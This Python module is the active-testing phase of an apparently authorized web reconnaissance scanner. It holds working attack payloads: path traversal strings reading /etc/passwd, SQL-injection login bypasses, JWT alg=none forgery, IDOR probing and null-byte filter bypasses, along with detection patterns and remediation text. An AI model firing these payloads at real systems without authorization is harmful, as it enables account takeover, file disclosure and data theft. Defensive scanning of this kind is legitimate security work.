"""Phase 11 - Active vulnerability testing (opt-in: --active / active.enabled).

SECURITY / SCOPE: this phase sends attack payloads (SQL injection, XSS, path traversal, JWT forgery,
login bypass attempts) to the target. Only run it against systems you own or are explicitly
authorized to test. Payloads are detection-only: no data is modified, nothing is written, and no
out-of-band callbacks are used. Login-bypass attempts do create real sessions on the target.

Inputs come from earlier phases: endpoints extracted from JavaScript (phase 7), content-discovery
hits (phase 6) and directory listings (phase 8).
"""

from __future__ import annotations

import base64
import json
import random
import re
import string
from typing import Any
from urllib.parse import parse_qsl, quote, urlencode, urljoin, urlparse, urlunparse

from reconpipe.net import HttpResult
from reconpipe.phases.base import Context, Phase
from reconpipe.phases.vulns import CANARY_HOST, REDIRECT_PARAMS
from reconpipe.utils import truncate

SQL_ERRORS = re.compile(
    r"SQLITE_ERROR|SQLite3?::|SQLITE_|You have an error in your SQL syntax|mysql_fetch|MySqlException|"
    r"ORA-\d{5}|PostgreSQL.{0,40}ERROR|pg_query\(|PSQLException|unterminated quoted string|"
    r"Unclosed quotation mark|Microsoft OLE DB|ODBC SQL Server|SQLServerException|SequelizeDatabaseError|"
    r"syntax error at or near|quoted string not properly terminated|SQL command not properly ended",
    re.IGNORECASE)
STACK_TRACE = re.compile(r"\bat [\w$.<>]+ \([^()\s]+:\d+:\d+\)|Traceback \(most recent call last\)|"
                         r"Exception in thread|<b>Fatal error</b>|\.java:\d+\)|System\.\w+Exception")
TRAVERSAL_OK = re.compile(r"root:[x*]?:0:0:|\[fonts\]|\[extensions\]|for 16-bit app support")
JWT_RE = re.compile(r"\beyJ[\w-]{8,}\.eyJ[\w-]{8,}\.[\w-]*")
SENSITIVE_KEYS = re.compile(r'"(password|passwordHash|hash|totpSecret|secret|token|apiKey|api_key|'
                            r'cardNum|cardNumber|ssn|creditCard|deluxeToken)"\s*:\s*"?[^",}\s]', re.IGNORECASE)

TRAVERSAL_PARAMS = {"file", "filename", "path", "filepath", "page", "doc", "document", "template", "include",
                    "inc", "dir", "folder", "download", "load", "read", "view", "lang", "style", "pdf"}
SSRF_PARAMS = {"url", "uri", "link", "src", "source", "image", "imageurl", "image_url", "img", "feed", "host",
               "webhook", "callback", "proxy", "fetch", "endpoint", "remote", "site", "domain"}
LOGIN_PATH = re.compile(r"/(?:rest/|api/)?(?:user/)?(?:login|signin|sign-in|authenticate|auth/login)$", re.IGNORECASE)
WHOAMI_PATH = re.compile(r"/(?:whoami|me|profile|account|current[_-]?user)$", re.IGNORECASE)
COLLECTION_PATH = re.compile(r"^/api/[A-Za-z]+/?$")
ID_PATH = re.compile(r"^/(?:rest|api)/[A-Za-z-]+/$")  # e.g. /rest/basket/ -> /rest/basket/{id}

TRAVERSAL_PAYLOADS = ["../../../../../../etc/passwd", "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
                      "....//....//....//....//etc/passwd", "..\\..\\..\\..\\..\\windows\\win.ini"]
LOGIN_PAYLOADS = ["' OR 1=1--", "' OR '1'='1'--", "admin'--"]


def _rand(n: int = 8) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def _with_param(url: str, name: str, value: str, raw: bool = False) -> str:
    """URL with one query parameter replaced. raw=True leaves the value unencoded (for %2f payloads)."""
    p = urlparse(url)
    qs = [(k, v) for k, v in parse_qsl(p.query, keep_blank_values=True) if k != name]
    query = urlencode(qs)
    piece = f"{name}={value if raw else quote(value, safe='')}"
    return urlunparse(p._replace(query=f"{query}&{piece}" if query else piece))


def _b64url(d: dict[str, Any]) -> str:
    return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).decode().rstrip("=")


def _jwt_payload(tok: str) -> dict[str, Any] | None:
    try:
        part = tok.split(".")[1]
        return json.loads(base64.urlsafe_b64decode(part + "=" * (-len(part) % 4)))
    except (IndexError, ValueError):
        return None


class ActivePhase(Phase):
    name = "active"
    title = "Active Vulnerability Testing"
    requires = ("probe", "js")

    async def run(self, ctx: Context) -> dict[str, Any]:
        cfg = ctx.cfg.section("active")
        if not cfg.get("enabled"):
            self.log.info("Active testing disabled (use --active on authorized targets)")
            return {"skipped": True, "reason": "not enabled (--active)", "tests": []}
        self.ctx = ctx
        self.max_endpoints = int(cfg.get("max_endpoints", 150))
        self.tests: list[dict[str, Any]] = []
        self.reported: set[tuple[str, str]] = set()
        self.token: str | None = None

        for base in ctx.live_base_urls():
            eps = self._endpoints(base)
            param_urls = [u for u in eps if urlparse(u).query]
            api_paths = [u for u in eps if not urlparse(u).query and re.search(r"/(api|rest)/", u)]
            await ctx.run_tasks(f"param fuzzing {base}", [(u, k) for u in param_urls
                                                          for k, _ in parse_qsl(urlparse(u).query, True)],
                                self._fuzz_param)
            await ctx.run_tasks(f"path injection {base}", api_paths[: self.max_endpoints], self._path_sqli)
            for u in eps:
                if LOGIN_PATH.search(urlparse(u).path):
                    await self._login_bypass(u)
            await self._jwt_checks(base, eps)
            await self._api_access(base, eps)
            await self._null_byte(base)

        return {"tests": self.tests, "token_obtained": bool(self.token),
                "stats": {"tests": len(self.tests), "vulnerable": sum(t["vulnerable"] for t in self.tests)}}

    # ----------------------------------------------------------------------------- inputs
    def _endpoints(self, base: str) -> list[str]:
        """Absolute same-origin URLs from JS endpoints and content hits, deduplicated."""
        out: dict[str, None] = {}
        raw = list(self.ctx.data("js").get("endpoints", []))
        for hits in self.ctx.data("content").get("results", {}).values():
            raw += [h["path"] for h in hits]
        for e in raw:
            e = e.strip()
            if e.startswith(("http://", "https://", "//")):
                u = ("http:" + e) if e.startswith("//") else e
                if urlparse(u).netloc != urlparse(base).netloc:
                    continue
            elif e.startswith("./"):
                u = base + e[1:]
            elif e.startswith("/"):
                u = base + e
            else:
                continue
            u = re.sub(r"(?<!:)//+", "/", u)
            out[u] = None
        # A bare search endpoint without parameters: try the conventional q=
        for u in list(out):
            if re.search(r"/search$", urlparse(u).path) and not urlparse(u).query:
                out[u + "?q=test"] = None
        return list(out)[: self.max_endpoints * 2]

    # ----------------------------------------------------------------------------- helpers
    def _record(self, test: str, url: str, vulnerable: bool, detail: str = "") -> None:
        self.tests.append({"test": test, "url": url, "vulnerable": vulnerable, "detail": truncate(detail, 300)})

    def _report(self, key: str, url: str, **kw: Any) -> None:
        """One finding per (key, endpoint path) so 5 payloads on the same bug count once."""
        k = (key, urlparse(url).path)
        if k not in self.reported:
            self.reported.add(k)
            self.finding(url=url, host=urlparse(url).netloc, **kw)

    def _verbose_error(self, r: HttpResult | None, url: str) -> None:
        if r and r.status >= 500 and STACK_TRACE.search(r.body):
            m = STACK_TRACE.search(r.body)
            self._report("verbose", urlparse(url)._replace(path="/", query="").geturl(),
                         title="Verbose error messages with stack traces", severity="low",
                         description="Server errors return stack traces that reveal file paths, frameworks "
                                     "and code structure.",
                         evidence=truncate(r.body[max(0, m.start() - 80): m.end() + 120], 400),
                         remediation="Return generic error pages in production; log details server-side.",
                         tags=["active", "verbose-error"])

    # ----------------------------------------------------------------------------- parameter fuzzing
    async def _fuzz_param(self, job: tuple[str, str]) -> None:
        url, name = job
        http = self.ctx.http
        orig = dict(parse_qsl(urlparse(url).query, True)).get(name, "") or "test"
        base_r = await http.get(_with_param(url, name, orig), max_body=200_000)
        base_err = bool(base_r and SQL_ERRORS.search(base_r.body))
        lname = name.lower()

        # SQL injection (error-based)
        for p in ("'", "\"", "')"):
            u = _with_param(url, name, orig + p)
            r = await http.get(u, max_body=200_000)
            self._verbose_error(r, u)
            m = SQL_ERRORS.search(r.body) if r else None
            if m and not base_err:
                self._record("sqli-error", u, True, m.group(0))
                self._report("sqli", url, title=f"SQL injection in parameter '{name}'", severity="high",
                             description=f"Appending {p!r} to '{name}' triggers a database error, so input is "
                                         "concatenated into SQL. Data can likely be dumped (e.g. UNION SELECT).",
                             evidence=f"GET {u} -> HTTP {r.status}: {truncate(r.body[max(0, m.start()-60):m.end()+100], 300)}",
                             remediation="Use parameterized queries / ORM bindings for every query.",
                             tags=["active", "sqli"])
                break
        else:
            self._record("sqli-error", url, False)

        # Reflected XSS (unencoded reflection into HTML)
        canary = f"rp{_rand(4)}"
        payload = f"{canary}\"'><zq{canary}>"
        u = _with_param(url, name, payload)
        r = await http.get(u, max_body=500_000)
        reflected = bool(r and f"<zq{canary}>" in r.body)
        is_html = bool(r and "html" in r.headers.get("content-type", ""))
        self._record("xss-reflected", u, reflected and is_html)
        if reflected and is_html:
            self._report("xss", url, title=f"Reflected XSS in parameter '{name}'", severity="medium",
                         description="The parameter is reflected into an HTML response without encoding.",
                         evidence=f"GET {u} reflected <zq{canary}> unencoded",
                         remediation="Context-aware output encoding; add a strict Content-Security-Policy.",
                         tags=["active", "xss"])

        # Path traversal
        if lname in TRAVERSAL_PARAMS or re.search(r"\.\w{2,4}$", orig):
            for p in TRAVERSAL_PAYLOADS:
                u = _with_param(url, name, p, raw="%" in p)
                r = await http.get(u, max_body=200_000)
                if r and r.status == 200 and TRAVERSAL_OK.search(r.body):
                    self._record("traversal", u, True)
                    self._report("traversal", url, title=f"Path traversal in parameter '{name}'", severity="high",
                                 description="The parameter reads arbitrary files from the server.",
                                 evidence=f"GET {u} -> {truncate(TRAVERSAL_OK.search(r.body).group(0), 80)}",
                                 remediation="Map identifiers to files server-side; never join user input "
                                             "into file paths.", tags=["active", "traversal"])
                    break
            else:
                self._record("traversal", url, False)

        # SSRF candidates (flagged, not exploited: no out-of-band callbacks)
        # (a URL value in a redirect-style parameter like ?to= is a redirect, not a fetch)
        redirect_names = {p.lower() for p in REDIRECT_PARAMS}
        if lname in SSRF_PARAMS or (orig.startswith(("http://", "https://")) and lname not in redirect_names):
            self._record("ssrf-candidate", url, True)
            self._report("ssrf", url, title=f"Possible SSRF parameter '{name}'", severity="info",
                         description="Parameter takes a URL. If the server fetches it, internal services "
                                     "and cloud metadata (169.254.169.254) may be reachable. Verify manually "
                                     "with an out-of-band callback.",
                         evidence=f"{url}", tags=["active", "ssrf"])

        # Open redirect (including allowlist bypass by embedding the original value)
        if lname in redirect_names:
            tries = [f"https://{CANARY_HOST}/", f"//{CANARY_HOST}/"]
            if orig.startswith("http"):
                tries.append(f"https://{CANARY_HOST}/?x={orig}")
            for p in tries:
                u = _with_param(url, name, p)
                r = await http.get(u, allow_redirects=False, max_body=2000)
                loc = r.headers.get("location", "") if r else ""
                if r and 300 <= r.status < 400 and re.match(rf"^(https?:)?//{re.escape(CANARY_HOST)}", loc):
                    self._record("open-redirect", u, True)
                    self._report("redirect", url, title=f"Open redirect via '{name}'", severity="medium",
                                 description="Users can be redirected to any site from a trusted URL"
                                             + (" (allowlist bypassed by embedding an allowed URL)."
                                                if "?x=" in p else "."),
                                 evidence=f"GET {u} -> {r.status} Location: {loc}",
                                 remediation="Redirect only to relative paths or exact allowlisted URLs.",
                                 tags=["active", "redirect"])
                    break

    # ----------------------------------------------------------------------------- path-based SQLi
    async def _path_sqli(self, url: str) -> None:
        u = url.rstrip("/") + "/1'"
        r = await self.ctx.http.get(u, max_body=200_000)
        self._verbose_error(r, u)
        m = SQL_ERRORS.search(r.body) if r else None
        self._record("sqli-path", u, bool(m))
        if m:
            self._report("sqli", url, title=f"SQL injection in path {urlparse(url).path}", severity="high",
                         description="A quote in the path segment triggers a database error.",
                         evidence=f"GET {u} -> HTTP {r.status}: {truncate(m.group(0), 120)}",
                         remediation="Use parameterized queries.", tags=["active", "sqli"])

    # ----------------------------------------------------------------------------- login bypass
    async def _post_json(self, url: str, body: dict[str, Any], token: str | None = None) -> HttpResult | None:
        headers = {"Content-Type": "application/json", "Accept": "application/json"}
        if token:
            headers["Authorization"] = f"Bearer {token}"
        return await self.ctx.http.request("POST", url, data=json.dumps(body), headers=headers, max_body=100_000)

    async def _login_bypass(self, url: str) -> None:
        bogus = f"{_rand()}@reconpipe.invalid"
        base = await self._post_json(url, {"email": bogus, "username": bogus, "password": _rand(12)})
        if not base or base.status == 404:
            return
        for p in LOGIN_PAYLOADS:
            r = await self._post_json(url, {"email": p, "username": p, "password": _rand(12)})
            self._verbose_error(r, url)
            if not r:
                continue
            tok = JWT_RE.search(r.body) or JWT_RE.search(r.headers.get("set-cookie", ""))
            if r.status == 200 and base.status != 200 and (tok or "token" in r.body.lower()):
                self.token = tok.group(0) if tok else self.token
                who = (_jwt_payload(self.token) or {}).get("data", {}) if self.token else {}
                as_user = who.get("email") or who.get("username") or "the first user in the table"
                self._record("sqli-login", url, True, p)
                self._report("auth-bypass", url, title="SQL injection authentication bypass", severity="critical",
                             description=f"Logging in with {p!r} as the username succeeds without a password, "
                                         f"returning a session for {as_user}.",
                             evidence=f"POST {url} {{\"email\": {p!r}}} -> HTTP 200 (bogus login -> {base.status})",
                             remediation="Use parameterized queries in the login query; add MFA.",
                             tags=["active", "auth-bypass", "sqli"])
                return
            m = SQL_ERRORS.search(r.body)
            if m:
                self._record("sqli-login", url, True, m.group(0))
                self._report("sqli", url, title="SQL injection in login form", severity="high",
                             description="Login input reaches a SQL query unescaped (database error returned).",
                             evidence=f"POST {url} -> {truncate(m.group(0), 120)}",
                             remediation="Use parameterized queries.", tags=["active", "sqli"])
        self._record("sqli-login", url, False)

    # ----------------------------------------------------------------------------- JWT checks
    async def _jwt_checks(self, base: str, eps: list[str]) -> None:
        if not self.token:
            return
        payload = _jwt_payload(self.token) or {}
        blob = json.dumps(payload)
        if SENSITIVE_KEYS.search(blob):
            self._report("jwt-data", base, title="Sensitive data in JWT payload", severity="medium",
                         description="The session token carries secrets (e.g. a password hash) readable by "
                                     "anyone who holds the token; JWT payloads are only base64-encoded.",
                         evidence=truncate(SENSITIVE_KEYS.search(blob).group(0), 80) + "...",
                         remediation="Keep only a user id and claims in the token.", tags=["active", "jwt-data"])
        who = next((u for u in eps if WHOAMI_PATH.search(urlparse(u).path) and "/rest/" in u), None) or \
            next((u for u in eps if WHOAMI_PATH.search(urlparse(u).path)), None)
        if not who:
            return
        anon = await self.ctx.http.get(who, max_body=50_000)
        email = str((payload.get("data") or {}).get("email") or payload.get("email") or payload.get("sub") or "")
        forged = f"{_b64url({'typ': 'JWT', 'alg': 'none'})}.{_b64url(payload)}."
        r = await self.ctx.http.get(who, headers={"Authorization": f"Bearer {forged}"}, max_body=50_000)
        ok = bool(r and r.status == 200 and email and email in r.body and not (anon and email in anon.body))
        self._record("jwt-alg-none", who, ok)
        if ok:
            self._report("jwt-forge", who, title="JWT signature not verified (alg=none accepted)",
                         severity="critical",
                         description="An unsigned token is accepted, so anyone can forge a session for any user.",
                         evidence=f"GET {who} with alg=none token -> HTTP 200 containing {email}",
                         remediation="Pin the expected algorithm and always verify signatures.",
                         tags=["active", "jwt-forge"])

    # ----------------------------------------------------------------------------- API access / IDOR
    async def _api_access(self, base: str, eps: list[str]) -> None:
        http = self.ctx.http
        auth = {"Authorization": f"Bearer {self.token}"} if self.token else None
        role = str(((_jwt_payload(self.token) or {}).get("data") or {}).get("role", "")) if self.token else ""

        for u in eps:
            path = urlparse(u).path
            if COLLECTION_PATH.match(path) and not urlparse(u).query:
                r = await http.get(u, max_body=500_000)
                if r and r.status == 200 and "json" in r.headers.get("content-type", ""):
                    s = SENSITIVE_KEYS.search(r.body) or re.search(r'"email"\s*:\s*"[^"@]+@', r.body)
                    self._record("unauth-api", u, bool(s))
                    if s:
                        self._report("unauth-api", u, title=f"Unauthenticated API exposes sensitive data: {path}",
                                     severity="high",
                                     description="The endpoint returns sensitive records without authentication.",
                                     evidence=truncate(s.group(0), 120),
                                     remediation="Require authentication and authorize per record.",
                                     tags=["active", "unauth-api"])

            if auth and ID_PATH.match(path):
                bodies = {}
                for i in (1, 2, 3):
                    r = await http.get(f"{u.rstrip('/')}/{i}", headers=auth, max_body=50_000)
                    if r and r.status == 200 and len(r.body) > 20:
                        bodies[i] = r.body
                distinct = len(set(bodies.values())) >= 2
                self._record("idor", u, distinct)
                if distinct:
                    admin = role.lower() == "admin"
                    self._report("idor", u, title=f"Possible IDOR on {path}{{id}}",
                                 severity="low" if admin else "high",
                                 description=f"One session can read records {sorted(bodies)} that belong to "
                                             "different objects." + (" The session is an admin, so confirm with "
                                                                     "a normal user account." if admin else ""),
                                 evidence=f"GET {path}1..3 with one token -> {len(bodies)} distinct 200 responses",
                                 remediation="Check object ownership on every request.", tags=["active", "idor"])

    # ----------------------------------------------------------------------------- file filter bypass
    async def _null_byte(self, base: str) -> None:
        """For directory listings found in phase 8: files blocked by type (403) fetched via %2500 suffix."""
        listings = [f["url"] for f in self.ctx.data("vulns").get("findings", [])
                    if f["title"] == "Directory listing enabled" and (f.get("url") or "").startswith(base)]
        for lst in listings:
            r = await self.ctx.http.get(lst, max_body=300_000)
            if not r:
                continue
            # Resolve hrefs exactly as a browser would, against the final listing URL
            files = list(dict.fromkeys(urljoin(r.final_url, h)
                                       for h in re.findall(r'href="([^"?#]+\.[\w.]+)"', r.body)))
            bypassed: list[tuple[str, str, int]] = []
            for f in files[:40]:
                fr = await self.ctx.http.get(f, max_body=2000)
                if not fr or fr.status not in (401, 403):
                    continue
                for suffix in ("%2500.md", "%2500.pdf", "%00.md"):
                    br = await self.ctx.http.get(f + suffix, max_body=5000)
                    if br and br.status == 200 and br.body.strip():
                        self._record("null-byte", f + suffix, True)
                        bypassed.append((urlparse(f).path, suffix, fr.status))
                        break
            if bypassed:
                _, suffix, status = bypassed[0]
                self._report("null-byte", lst, title="File type restriction bypassed with null byte",
                             severity="high",
                             description=f"{len(bypassed)} file(s) blocked with HTTP {status} are served when "
                                         f"'{suffix}' is appended, so the file-type filter can be skipped.",
                             evidence="\n".join(f"GET {p}{s} -> 200" for p, s, _ in bypassed),
                             remediation="Validate the decoded filename; reject %00 and encoded variants.",
                             tags=["active", "traversal"])
